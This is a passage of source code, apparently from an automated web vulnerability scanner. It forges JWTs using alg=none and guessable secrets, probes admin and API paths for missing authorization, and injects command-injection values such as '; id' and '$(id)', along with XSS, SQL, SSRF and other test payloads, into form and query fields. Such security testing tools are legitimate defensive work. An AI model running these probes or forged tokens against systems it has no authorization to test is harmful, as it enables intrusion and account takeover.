  const cookies = typeof page.response.headers.getSetCookie === "function" ? page.response.headers.getSetCookie() : [];
  const cookieText = cookies.join("; ");
  const jwtMatch = cookieText.match(/eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/);
  const jwt = jwtMatch ? jwtInfo(jwtMatch[0]) : null;
  if (jwt) {
    observations.push({ type: "session.jwt", header: jwt.header, payload: jwt.payload });
    if (String(jwt.header?.alg || "").toLowerCase() === "none") {
      findings.push(finding("web.session.jwt.alg", "JWT accepts the none algorithm", "critical", "A JWT with alg=none was observed. An attacker can forge tokens if the server accepts unsigned tokens.", "Reject alg=none and pin the expected signing algorithm.", evidence(target.href, "GET /", redact(jwtMatch[0]), "A JWT with alg=none was found."), { wstg: ["WSTG-SESS-06"], owasp: ["A02", "A07"], cwe: ["CWE-347"], confidence: "high" }));
    }
    const exp = Number(jwt.payload?.exp);
    if (exp && exp * 1000 > Date.now() + 30 * 24 * 60 * 60 * 1000) {
      findings.push(finding("web.session.jwt.expiry", "JWT has a very long expiry", "medium", "The JWT expiry is more than 30 days. A stolen token remains usable for a long time.", "Use short-lived access tokens and rotate refresh tokens.", evidence(target.href, "GET /", `exp=${new Date(exp * 1000).toISOString()}`, "The JWT expiry was excessive."), { wstg: ["WSTG-SESS-06"], owasp: ["A07"], cwe: ["CWE-613"], confidence: "medium" }));
    }
  }
  const authToken = ctx.authToken || String(ctx.authHeaders?.Authorization || "").replace(/^Bearer\s+/i, "");
  const authJwt = jwtInfo(authToken);
  if (authJwt) {
    observations.push({ type: "session.jwt.auth", header: authJwt.header, payload: authJwt.payload });
    if (String(authJwt.header?.alg || "").toLowerCase() === "none") {
      findings.push(finding("web.session.jwt.auth.alg", "JWT uses the none algorithm", "critical", "The session JWT uses alg=none. An attacker can forge unsigned tokens if the server accepts them.", "Reject alg=none and pin the expected signing algorithm.", evidence(target.href, "Authorization header", redact(authToken), "The session JWT used alg=none."), { wstg: ["WSTG-SESS-06"], owasp: ["A02", "A07"], cwe: ["CWE-347"], confidence: "high" }));
    }
    const exp = Number(authJwt.payload?.exp);
    if (!exp) {
      findings.push(finding("web.session.jwt.auth.noexp", "JWT has no expiry", "medium", "The session JWT has no exp claim. A stolen token remains usable until the signing key changes.", "Issue short-lived tokens with an exp claim and rotate refresh tokens.", evidence(target.href, "Authorization header", redact(authToken), "The session JWT had no exp claim."), { wstg: ["WSTG-SESS-06"], owasp: ["A07"], cwe: ["CWE-613"], confidence: "high" }));
    } else if (exp * 1000 > Date.now() + 30 * 24 * 60 * 60 * 1000) {
      findings.push(finding("web.session.jwt.auth.expiry", "JWT has a very long expiry", "medium", "The session JWT expiry is more than 30 days. A stolen token remains usable for a long time.", "Use short-lived access tokens and rotate refresh tokens.", evidence(target.href, "Authorization header", `exp=${new Date(exp * 1000).toISOString()}`, "The session JWT expiry was excessive."), { wstg: ["WSTG-SESS-06"], owasp: ["A07"], cwe: ["CWE-613"], confidence: "medium" }));
    }
  }
  const rawToken = ctx.authToken || String(ctx.authHeaders?.Authorization || "").replace(/^Bearer\s+/i, "");
  if (authJwt && rawToken.split(".").length === 3) {
    const [rawHeader, rawPayload] = rawToken.split(".");
    let protectedEndpoint = null;
    for (const path of ["/api/auth/me", "/api/me", "/api/profile", "/api/users/me", "/api/users/current"]) {
      try {
        const result = await request(new URL(path, target.origin).href, { ...ctx, headers: { ...ctx.authHeaders, Authorization: `Bearer ${rawToken}` }, follow: 0 });
        if (result.response.status === 200 && /email|user|id|name/i.test(result.body)) { protectedEndpoint = new URL(path, target.origin).href; break; }
      } catch { /* ignore */ }
    }
    if (protectedEndpoint) {
      const noneHeader = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url");
      const noneToken = `${noneHeader}.${rawPayload}.`;
      const noneResult = await request(protectedEndpoint, { ...ctx, headers: { ...ctx.authHeaders, Authorization: `Bearer ${noneToken}` }, follow: 0 }).catch(() => null);
      if (noneResult && noneResult.response.status === 200) {
        findings.push(finding("web.session.jwt.none_accepted", "JWT alg=none is accepted", "critical", "A token with alg=none and no signature was accepted by a protected endpoint. An attacker can forge arbitrary identities.", "Reject alg=none and pin the expected signing algorithm.", evidence(protectedEndpoint, `GET ${protectedEndpoint} (alg=none)`, truncate(redact(noneResult.body), 500), "The forged token was accepted."), { wstg: ["WSTG-SESS-06"], owasp: ["A02", "A07"], cwe: ["CWE-347"], confidence: "high" }));
      }
      const weakSecrets = ["secret", "password", "changeme", "jwt", "test", "your-256-bit-secret", "supersecret", "secretkey"];
      for (const secret of weakSecrets) {
        const signature = crypto.createHmac("sha256", secret).update(`${rawHeader}.${rawPayload}`).digest("base64url");
        const forged = `${rawHeader}.${rawPayload}.${signature}`;
        const result = await request(protectedEndpoint, { ...ctx, headers: { ...ctx.authHeaders, Authorization: `Bearer ${forged}` }, follow: 0 }).catch(() => null);
        if (result && result.response.status === 200) {
          findings.push(finding("web.session.jwt.weak_secret", "JWT is signed with a guessable secret", "critical", `The JWT signature was accepted with the common secret "${secret}". An attacker can forge tokens.`, "Use a long random signing key stored outside the repository and rotate it after exposure.", evidence(protectedEndpoint, `GET ${protectedEndpoint} (HS256 secret candidate)`, truncate(redact(result.body), 500), "The forged token was accepted."), { wstg: ["WSTG-SESS-06"], owasp: ["A02", "A07"], cwe: ["CWE-347", "CWE-798"], confidence: "high" }));
          break;
        }
      }
    }
  }
  const forms = htmlForms(page.body, target.href);
  const postForms = forms.filter((form) => form.method === "POST");
  // Empty POST forms are usually search/logout shells; they are not
  // state-changing application actions and cannot establish CSRF exposure.
  const stateChangingForms = postForms.filter((form) => (
    Array.isArray(form.fields)
    && form.fields.some((field) => field.name && !["submit", "button", "reset", "image"].includes(String(field.type || "").toLowerCase()))
  ));
  const missingCsrf = stateChangingForms.filter((form) => !form.fields.some((field) => /csrf|token|authenticity/i.test(field.name)));
  if (missingCsrf.length) {
    findings.push(finding("web.session.csrf", "State-changing forms lack CSRF tokens", "medium", `${missingCsrf.length} POST form(s) do not include a CSRF token. An attacker can submit them on behalf of an authenticated user.`, "Add per-session CSRF tokens and validate them server-side; use SameSite cookies as defense-in-depth.", evidence(missingCsrf[0].action, `GET ${missingCsrf[0].action}`, JSON.stringify(missingCsrf[0].fields), "POST forms were inspected."), { wstg: ["WSTG-SESS-05"], owasp: ["A01"], cwe: ["CWE-352"], confidence: "medium" }));
  }
  const jarCookies = cookieHeader(ctx.jar, target).split(";").map((item) => item.trim()).filter(Boolean);
  observations.push({ type: "session.cookies", count: jarCookies.length, post_forms: stateChangingForms.length, missing_csrf: missingCsrf.length });
  return { status: completionStatus(findings), reason: `Inspected ${jarCookies.length} cookie(s), ${stateChangingForms.length} state-changing POST form(s), JWT: ${jwt ? "present" : "none"}.`, observations, findings };
}

async function runAccess(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const baseline = await baselineFor(ctx);
  const authHeaders = { ...(ctx.authHeaders || {}), ...(ctx.auth?.headers || {}) };
  const cookie = cookieHeader(ctx.jar, target);
  if (cookie) authHeaders.Cookie = cookie;
  if (!baseline) {
    return { status: "failed", reason: "The target was not reachable; authorization paths were not tested.", observations, findings };
  }
  const seedPaths = [
    "/admin", "/administrator", "/administration", "/dashboard", "/manage",
    "/api/admin", "/api/administrator", "/api/settings", "/api/config",
    "/api/users", "/api/accounts", "/api/profile", "/api/me",
    "/api/orders", "/api/baskets", "/api/carts", "/api/products",
    "/api/addresses", "/api/cards", "/api/feedbacks",
    "/api/auth/me", "/api/session", "/api/version", "/api/status",
    "/rest/admin", "/rest/admin/application-version", "/actuator/info",
  ];
  const discoveredAccessPaths = await discoverOpenApiPaths(ctx, 15);
  const paths = [...new Set([...seedPaths, ...discoveredAccessPaths])].slice(0, 40);
  for (const path of paths) {
    try {
      // Use a fresh cookie jar and no auth headers for the anonymous check.
      const result = await request(new URL(path, target.origin).href, { ...ctx, headers: {}, jar: new Map(), follow: 0 });
      if (result.response.status !== 200 || isSpaFallback(result, baseline)) continue;
      const looksJson = /^\s*[\[{]/.test(result.body.trim());
      const sensitive = jsonLooksSensitive(result.body)
        || /application-version|authentication-details/i.test(path)
        || (looksJson && /"(version|users|email|role|password|token)"\s*:/i.test(result.body));
      observations.push({ type: "access.path", path, status: 200, json: looksJson, sensitive });
      if (sensitive) {
        findings.push(finding(`web.access.${path.replace(/[^a-z0-9]+/gi, ".")}`, `Unauthenticated access to ${path}`, "high", `The endpoint ${path} returned HTTP 200 without an authenticated session. It exposes administrative functions, version information, or user data.`, "Require authentication and authorization on the endpoint; return 401/403 for anonymous callers.", evidence(new URL(path, target.origin).href, `GET ${path}`, truncate(redact(result.body), 800), "The endpoint was reachable anonymously."), { wstg: ["WSTG-ATHZ-01", "WSTG-ATHZ-02"], owasp: ["A01"], cwe: ["CWE-862"], confidence: "high" }));
      }
    } catch { /* ignore */ }
  }

  const authUserId = jwtAuthUserId(ctx);
  const hasSession = Object.keys(authHeaders).length > 0;
  if (hasSession && authUserId) {
    const jwt = jwtInfo(ctx.authToken || String(authHeaders.Authorization || "").replace(/^Bearer\s+/i, ""));
    const basketId = jwt?.payload?.bid != null ? String(jwt.payload.bid) : null;
    const objectPaths = ["/api/users/1", "/api/accounts/1", "/api/orders/1", "/api/baskets/1", "/api/carts/1", "/api/addresses/1", "/api/cards/1"];
    for (const path of objectPaths) {
      const objectId = path.split("/").pop();
      if (/\/api\/(users|Users|accounts)\//.test(path) && objectId === authUserId) continue;
      if (/\/api\/(baskets|carts)\//.test(path) && basketId && objectId === basketId) continue;
      try {
        const result = await request(new URL(path, target.origin).href, { ...ctx, headers: authHeaders, follow: 0 });
        if (result.response.status !== 200 || isSpaFallback(result, baseline)) continue;
        const body = String(result.body || "");
        const owner = body.match(/"(?:UserId|user_id|userId)"\s*:\s*"?([0-9]+)"?/i)?.[1] || null;
        if (owner && owner === authUserId) continue;
        if (jsonLooksSensitive(body) || owner) {
          findings.push(finding(`web.access.idor.${path.replace(/[^a-z0-9]+/gi, ".")}`, `Object-level authorization issue at ${path}`, "high", `The authenticated request to ${path} returned an object that does not appear to belong to the current user. A user may be able to read other users' objects.`, "Enforce object ownership checks on every request and use unguessable identifiers.", evidence(new URL(path, target.origin).href, `GET ${path}`, truncate(redact(body), 800), "The object endpoint returned another user's data."), { wstg: ["WSTG-ATHZ-04"], owasp: ["A01"], cwe: ["CWE-639"], confidence: "medium" }));
        }
      } catch { /* ignore */ }
    }
  }
  return { status: completionStatus(findings), reason: `Checked ${paths.length} administrative/API paths anonymously${hasSession ? ` and ${authUserId ? "object-level authorization with the supplied session" : "authenticated paths"}` : ""}.`, observations, findings };
}

function formPayloadRequest(form, fieldName, payload, target) {
  const method = String(form.method || "GET").toUpperCase();
  const params = new URLSearchParams();
  for (const field of form.fields) {
    const type = String(field.type || "text").toLowerCase();
    if (["button", "reset", "file", "image"].includes(type)) continue;
    if (type === "submit") {
      // Many applications only execute the action when the submit button's
      // name/value is present (DVWA does this).
      if (field.name) params.set(field.name, field.value || "Submit");
      continue;
    }
    if (field.name === fieldName) {
      params.set(field.name, payload);
    } else if (type === "checkbox" || type === "radio") {
      if (field.checked) params.set(field.name, field.value || "on");
    } else {
      params.set(field.name, field.value || "");
    }
  }
  const action = new URL(form.action || target.href, target.origin);
  if (method === "GET") {
    action.search = params.toString();
    return { url: action.href, method: "GET", body: null, headers: {} };
  }
  return {
    url: action.href,
    method: "POST",
    body: params.toString(),
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
  };
}

async function probeInput(ctx, point, payload) {
  const spec = point.kind === "form"
    ? formPayloadRequest(point.form, point.name, payload, ctx.target)
    : point.kind === "static"
      ? (() => {
        const url = new URL(point.url);
        url.searchParams.set(point.name, payload);
        const method = String(point.method || "GET").toUpperCase();
        const body = method === "GET" ? null : new URLSearchParams({ [point.name]: payload }).toString();
        return {
          url: url.href,
          method,
          body,
          headers: body ? { "Content-Type": "application/x-www-form-urlencoded" } : {},
        };
      })()
      : (() => {
        const url = new URL(point.url);
        url.searchParams.set(point.name, payload);
        return { url: url.href, method: "GET", body: null, headers: {} };
      })();
  const started = Date.now();
  const result = await request(spec.url, {
    ...ctx,
    method: spec.method,
    headers: { ...(ctx.authHeaders || {}), ...(spec.headers || {}) },
    body: spec.body,
    follow: 0,
  });
  return {
    ...result,
    duration_ms: Date.now() - started,
    request_url: spec.url,
    request_method: spec.method,
    request_body: spec.body,
  };
}

async function probeDuplicateInput(ctx, point, first, second) {
  const url = new URL(point.url);
  url.searchParams.set(point.name, first);
  url.searchParams.append(point.name, second);
  const started = Date.now();
  const result = await request(url.href, {
    ...ctx,
    method: "GET",
    headers: { ...(ctx.authHeaders || {}) },
    follow: 0,
  });
  return {
    ...result,
    duration_ms: Date.now() - started,
    request_url: url.href,
    request_method: "GET",
    request_body: null,
  };
}

function inputEvidence(result, claim) {
  const requestLine = `${result.request_method || "GET"} ${result.request_url || result.url?.href || ""}${result.request_body ? `\n${result.request_body}` : ""}`;
  return evidence(result.request_url || result.url?.href || "", requestLine, truncate(redact(result.body), 800), claim);
}

// Raw markup in a text/plain or JSON error is not executable XSS. Only treat
// a reflection as script execution risk when the response is a markup type.
function responseIsMarkup(result) {
  const type = String(result?.response?.headers?.get?.("content-type") || "").toLowerCase();
  return !type || /(?:html|xml|svg)/.test(type);
}

async function runInput(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const discovered = await collectTargets(ctx);
  const requestUrls = [...new Set([
    target.href,
    ...discovered.links,
    ...discovered.queryPoints.map((item) => item.url),
  ])].filter((value) => {
    try { return new URL(value).origin === target.origin; } catch { return false; }
  }).slice(0, 200);
  observations.push({
    type: "request_map",
    urls: requestUrls,
    forms: discovered.forms.slice(0, 50),
    query_points: discovered.queryPoints.slice(0, 100),
    params: discovered.params.slice(0, 100),
  });
  const marker = `ss${crypto.randomBytes(4).toString("hex")}`;
  const queryNames = [...new Set(discovered.params)]
    .filter((name) => !/csrf|token|password|submit|search-button/i.test(name))
    .slice(0, 20);
  const fallback = ["q", "search", "id", "page", "url", "next", "redirect", "file", "path", "name"];
  const queryParams = queryNames.length ? queryNames : (discovered.forms.length ? [] : fallback);
  const points = [];
  const staticPoints = [];
  for (const hint of Array.isArray(ctx.staticHints) ? ctx.staticHints.slice(0, 40) : []) {
    let hintUrl;
    try { hintUrl = new URL(hint.absolute_url || hint.path, target.href); } catch { continue; }
    if (hintUrl.origin !== target.origin) continue;
    for (const name of (Array.isArray(hint.params) ? hint.params : []).slice(0, 6)) {
      staticPoints.push({
        kind: "static",
        name,
        url: hintUrl.href,
        method: String(hint.method || "GET").toUpperCase(),
        classes: Array.isArray(hint.classes) ? hint.classes : [],
        source: hint.source || null,
      });
    }
  }
  points.push(...staticPoints);
  // Real form fields are higher-value than guessing fallback query names.
  for (const form of discovered.forms.filter((item) => !/\/(?:logout|login|setup|security)\.php(?:[?#]|$)/i.test(item.action || "")).slice(0, 12)) {
    for (const field of form.fields) {
      const type = String(field.type || "text").toLowerCase();
      if (["submit", "button", "reset", "file", "image"].includes(type)) continue;
      points.push({ kind: "form", name: field.name, form });
    }
  }
  const queryTargets = Array.isArray(discovered.queryPoints) && discovered.queryPoints.length
    ? discovered.queryPoints
    : queryParams.map((name) => ({ url: target.href, name }));
  for (const targetPoint of queryTargets) {
    const url = new URL(targetPoint.url);
    url.searchParams.set(targetPoint.name, "1");
    points.push({ kind: "query", name: targetPoint.name, url: url.href });
  }
  const selected = [];
  const seen = new Set();
  for (const point of points) {
    const key = point.kind === "form"
      ? `form|${point.form.action}|${point.name}`
      : point.kind === "static"
        ? `static|${point.method}|${point.url}|${point.name}`
        : `query|${point.name}`;
    if (seen.has(key)) continue;
    seen.add(key);
    selected.push(point);
    if (selected.length >= 40) break;
  }

  const priorityNames = /^(id|q|search|name|ip|page|file|path|url|redirect|next|target|txtName|mtxMessage|username|email|comment|query)$/i;
  selected.sort((a, b) => Number(priorityNames.test(b.name)) - Number(priorityNames.test(a.name)));
  const callback = selected.some((point) => isUrlLike(point.name)) ? await startCallback() : null;
  const payloads = buildPayloads(marker, callback ? { host: callback.host, port: callback.port } : null);
  let currentPoint = selected[0] || null;
  let budgetExhausted = false;
  let hppTested = false;
  let csvTested = false;

  const addFinding = (key, title, severity, impact, recommendation, result, claim, extra = {}) => {
    if (findings.some((item) => item.key === key)) return;
    const item = finding(key, title, severity, impact, recommendation, inputEvidence(result, claim), {
      wstg: extra.wstg || ["WSTG-INPV-01"],
      owasp: extra.owasp || ["A03"],
      cwe: extra.cwe || ["CWE-74"],
      confidence: extra.confidence || "medium",
      proof_of_concept: extra.proof_of_concept || null,
    });
    if (extra.remediation) item.remediation = extra.remediation;
    findings.push(item);
  };

  try {
    for (const point of selected) {
      currentPoint = point;
      const name = point.name;
      const pointLabel = point.kind === "form"
        ? `${name}.form.${new URL(point.form.action, ctx.target.origin).pathname.replace(/[^a-z0-9]+/gi, ".").replace(/^\.+|\.+$/g, "") || "root"}`
        : name;
      let found = false;
      try {
        // Command-like parameters are tested first with a payload whose output
        // marker can only come from shell execution (uid=), not reflection.
        if (isCommandLike(name)) {
          for (const payload of ["; id", "| id", "&& id", "$(id)", "`id`"]) {
            const result = await probeInput(ctx, point, payload);
            if (/uid=\d+\([^)]*\)\s+gid=\d+\(/i.test(result.body)) {
              addFinding(`web.input.command.${pointLabel}`, `Command injection in ${name}`, "critical",
                `The parameter ${name} executed a shell command; the response contained the output of id. An attacker can run arbitrary commands on the server.`,
                "Do not pass user input to a shell. Use an argument-array process API and allowlist the command and its arguments.",
                result, "The response contained shell id output.", {
                  wstg: ["WSTG-INPV-12"], owasp: ["A03"], cwe: ["CWE-78"], confidence: "high",
                  remediation: { kind: "patch", status: "needs_validation", summary: "Use an argument array or allowlisted command; never concatenate input into a shell string.", diff: `--- a/server/ping.js\n+++ b/server/ping.js\n@@\n- exec("ping -c 4 " + ip);\n+ execFile("ping", ["-c", "4", ip], { timeout: 5000 });` },
                });
              found = true;
              break;
            }
          }
        }
        for (const payload of payloads.xss.slice(0, 5)) {
          const result = await probeInput(ctx, point, payload);
          if (responseIsMarkup(result) && looksLikeReflection(result.body, payload)) {
            addFinding(`web.input.xss.${pointLabel}`, `Reflected XSS in ${name}`, "high",
              `The payload sent in ${name} was reflected unencoded in the response. A crafted request can execute script in a victim's browser.`,
              "Contextually encode all reflected input and deploy a strict Content-Security-Policy.",
              result, "The exact XSS payload was reflected.", {
                wstg: ["WSTG-INPV-01", "WSTG-INPV-02"], owasp: ["A03"], cwe: ["CWE-79"], confidence: "medium",
                remediation: { kind: "patch", status: "needs_validation", summary: "Encode untrusted input for the output context and avoid raw HTML sinks.", diff: `--- a/templates/search.ejs\n+++ b/templates/search.ejs\n@@\n- <%- userInput %>\n+ <%= userInput %>\n// Or, in DOM code:\n- element.innerHTML = userInput;\n+ element.textContent = userInput;` },
                proof_of_concept: { type: "http", title: "Reflected XSS", language: "bash", code: `curl -sS '${result.request_url}'`, expected_vulnerable: "The payload is reflected unencoded.", expected_fixed: "The payload is encoded or rejected.", safety: "read_only", status: "ready_for_manual_validation", confidence: "medium", preconditions: ["Authorized target."], steps: ["Send the request.", "Check whether the payload executes."], notes: [], cleanup: [] },
              });
            found = true;
            break;
          }
        }
        {
          for (const payload of payloads.sqli.slice(0, 8)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeSqlError(result.body)) {
              addFinding(`web.input.sqli.${pointLabel}`, `SQL error triggered by ${name}`, "high",
                `The value sent in ${name} produced a database error. The parameter may be concatenated into a SQL query.`,
                "Use parameterized queries and suppress database errors in responses.",
                result, "A database error was returned.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-89"], confidence: "high",
                  remediation: { kind: "patch", status: "needs_validation", summary: "Use bound parameters instead of concatenating the search value into SQL.", diff: `--- a/server/search.js\n+++ b/server/search.js\n@@\n- const sql = "SELECT * FROM Products WHERE name LIKE '%" + q + "%'";\n- db.all(sql);\n+ const sql = "SELECT * FROM Products WHERE name LIKE ?";\n+ db.all(sql, ["%" + q + "%"]);` },
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const pair of payloads.sqliBoolean.slice(0, 2)) {
            const truthy = await probeInput(ctx, point, pair.truthy);
            const falsy = await probeInput(ctx, point, pair.falsy);
            const lengthDelta = Math.abs((truthy.body || "").length - (falsy.body || "").length);
            const statusDelta = truthy.response.status !== falsy.response.status;
            if (statusDelta || lengthDelta > Math.max(48, Math.round((truthy.body || "").length * 0.15))) {
              addFinding(`web.input.sqli_boolean.${pointLabel}`, `Boolean-based SQL injection in ${name}`, "high",
                `True and false SQL conditions returned materially different responses through ${name}. This can allow data extraction one bit at a time.`,
                "Use parameterized queries and return a consistent response for valid and invalid records.",
                truthy, "The true/false responses differed.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-89"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && ctx.budget.used + 4 < ctx.budget.max) {
          for (const payload of payloads.sqliTime.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (result.duration_ms >= 2500) {
              addFinding(`web.input.sqli_time.${pointLabel}`, `Time-based SQL injection in ${name}`, "high",
                `A time-delay payload sent through ${name} delayed the response by ${result.duration_ms}ms, consistent with a time-based SQL injection.`,
                "Use parameterized queries and do not concatenate input into SQL.",
                result, "The response was delayed by the time-based payload.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-89"], confidence: "high",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.redirect.slice(0, 4)) {
            const result = await probeInput(ctx, point, payload);
            const location = result.response.headers.get("location") || "";
            if (looksLikeRedirect(location)) {
              addFinding(`web.input.redirect.${pointLabel}`, `Open redirect in ${name}`, "medium",
                `The parameter ${name} controls a redirect to an arbitrary host. Attackers can use the trusted domain for phishing or token theft.`,
                "Allowlist redirect destinations and reject external URLs.",
                result, "The redirect left the approved origin.", {
                  wstg: ["WSTG-INPV-04"], owasp: ["A01"], cwe: ["CWE-601"], confidence: "high",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && isFileLike(name)) {
          for (const payload of payloads.traversal.slice(0, 5)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeTraversal(result.body)) {
              addFinding(`web.input.traversal.${pointLabel}`, `Path traversal in ${name}`, "high",
                `The parameter ${name} accepted a traversal payload and returned a local file. An attacker can read files outside the intended directory.`,
                "Canonicalize the path, reject traversal sequences, and use an allow-list of files.",
                result, "Local file content was returned.", {
                  wstg: ["WSTG-INPV-01", "WSTG-ATHZ-01"], owasp: ["A01", "A03"], cwe: ["CWE-22"], confidence: "high",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && isCommandLike(name)) {
          for (const payload of payloads.command.slice(0, 4)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeCommand(result.body)) {
              addFinding(`web.input.command.${pointLabel}`, `Command injection in ${name}`, "critical",
                `The parameter ${name} accepted a shell metacharacter payload and returned the output of id. An attacker can execute operating-system commands.`,
                "Never pass user input to a shell. Use a fixed command with an allow-list of arguments.",
                result, "The response contained the output of id.", {
                  wstg: ["WSTG-INPV-12"], owasp: ["A03"], cwe: ["CWE-78"], confidence: "high",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.ssti.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeSsti(result.body)) {
              addFinding(`web.input.ssti.${pointLabel}`, `Server-side template injection in ${name}`, "critical",
                `A template expression sent through ${name} was evaluated by the server (7331*3 returned 21993). An attacker may be able to execute code in the template engine.`,
                "Do not render user input as a template. Use static templates and pass data as values.",
                result, "The template expression was evaluated.", {
                  wstg: ["WSTG-INPV-18"], owasp: ["A03"], cwe: ["CWE-94"], confidence: "high",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && payloads.ssrf.length && isUrlLike(name)) {
          for (const payload of payloads.ssrf.slice(0, 2)) {
            callback.requests.length = 0;
            const result = await probeInput(ctx, point, payload).catch(() => null);
            await sleep(500);
            if (callback.requests.length) {
              addFinding(`web.input.ssrf.${pointLabel}`, `Server-side request forgery in ${name}`, "high",
                `The server fetched a callback URL supplied through ${name}. An attacker can reach internal services or cloud metadata.`,
                "Allowlist outbound destinations and block private, loopback, and link-local addresses.",
                { ...(result || {}), body: `Callback received: ${JSON.stringify(callback.requests[0]?.url || "")}` },
                "The target called back.", {
                  wstg: ["WSTG-INPV-19"], owasp: ["A10"], cwe: ["CWE-918"], confidence: "high",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.xxe.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeXxe(result.body)) {
              addFinding(`web.input.xxe.${pointLabel}`, `XML external entity injection in ${name}`, "high",
                `An XML payload sent through ${name} produced XML parser errors or local file content. The parser may resolve external entities.`,
                "Disable DTD and external entity processing in every XML parser.",
                result, "The XML payload reached a parser or returned local file content.", {
                  wstg: ["WSTG-INPV-07"], owasp: ["A05"], cwe: ["CWE-611"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.nosql.slice(0, 3)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeNosql(result.body)) {
              addFinding(`web.input.nosql.${pointLabel}`, `NoSQL injection in ${name}`, "high",
                `A NoSQL operator payload sent through ${name} produced a database error or operator reference. The value may reach a document query unsafely.`,
                "Type-check every value and reject operator objects from untrusted input.",
                result, "A NoSQL operator or database error was observed.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-943"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.ldap.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeLdap(result.body)) {
              addFinding(`web.input.ldap.${pointLabel}`, `LDAP injection in ${name}`, "medium",
                `An LDAP filter payload sent through ${name} produced a directory parser error or LDAP reference.`,
                "Escape LDAP filter metacharacters and validate values before building filters.",
                result, "An LDAP error or directory reference was observed.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-90"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.jndi.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeJndi(result.body)) {
              addFinding(`web.input.jndi.${pointLabel}`, `JNDI injection in ${name}`, "critical",
                `A JNDI payload sent through ${name} reached a naming lookup. This can lead to remote code execution or outbound requests.`,
                "Never resolve JNDI names from untrusted input and disable remote codebase loading.",
                result, "A JNDI lookup reference was observed.", {
                  wstg: ["WSTG-INPV-10"], owasp: ["A03"], cwe: ["CWE-917"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.crlf.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            const headerText = [...result.response.headers.entries()].map(([key, value]) => `${key}: ${value}`).join("\n");
            if (looksLikeCrlf(headerText, result.body)) {
              addFinding(`web.input.crlf.${pointLabel}`, `CRLF injection in ${name}`, "medium",
                `A CRLF payload sent through ${name} reached a response header or body sink.`,
                "Reject CR and LF characters in header values and never build headers from raw input.",
                result, "The injected header marker was observed.", {
                  wstg: ["WSTG-INPV-15"], owasp: ["A03"], cwe: ["CWE-113"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.xpath.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeXpath(result.body)) {
              addFinding(`web.input.xpath.${pointLabel}`, `XPath injection in ${name}`, "high",
                `An XPath expression sent through ${name} produced an XPath error or parser reference.`,
                "Use parameterized XPath queries or an allow-list of values; never concatenate input into an XPath expression.",
                result, "An XPath error or parser reference was observed.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-643"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found) {
          for (const payload of payloads.xslt.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeXslt(result.body)) {
              addFinding(`web.input.xslt.${pointLabel}`, `XSLT injection in ${name}`, "high",
                `An XSLT expression sent through ${name} reached a transformer and produced an XSLT error or evaluation marker.`,
                "Do not compile untrusted XSLT. Use fixed stylesheets and pass values as data.",
                result, "An XSLT transformer or error was observed.", {
                  wstg: ["WSTG-INPV-05"], owasp: ["A03"], cwe: ["CWE-91"], confidence: "medium",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && (isFileLike(name) || isUrlLike(name))) {
          for (const payload of payloads.lfi.slice(0, 3)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeLfi(result.body)) {
              addFinding(`web.input.lfi.${pointLabel}`, `Local file inclusion in ${name}`, "critical",
                `A file wrapper or traversal payload sent through ${name} returned local file content.`,
                "Use an allow-list of files or object keys, canonicalize paths, and disable dangerous stream wrappers.",
                result, "Local file content or a wrapper stream was returned.", {
                  wstg: ["WSTG-INPV-01"], owasp: ["A01", "A03"], cwe: ["CWE-98"], confidence: "high",
                });
              found = true;
              break;
            }
          }
        }
        if (!found && /data|state|session|token|cookie|object|payload|view|serialized/i.test(name)) {
          for (const payload of payloads.deserialization.slice(0, 2)) {
            const result = await probeInput(ctx, point, payload);
            if (looksLikeDeserialization(result.body)) {
              addFinding(`web.input.deserialization.${pointLabel}`, `Unsafe deserialization in ${name}`, "critical",
                `A serialized object payload sent through ${name} produced a deserialization error or class-loading reference.`,
                "Never deserialize untrusted data. Use signed, typed, allow-listed formats and reject serialized object formats.",
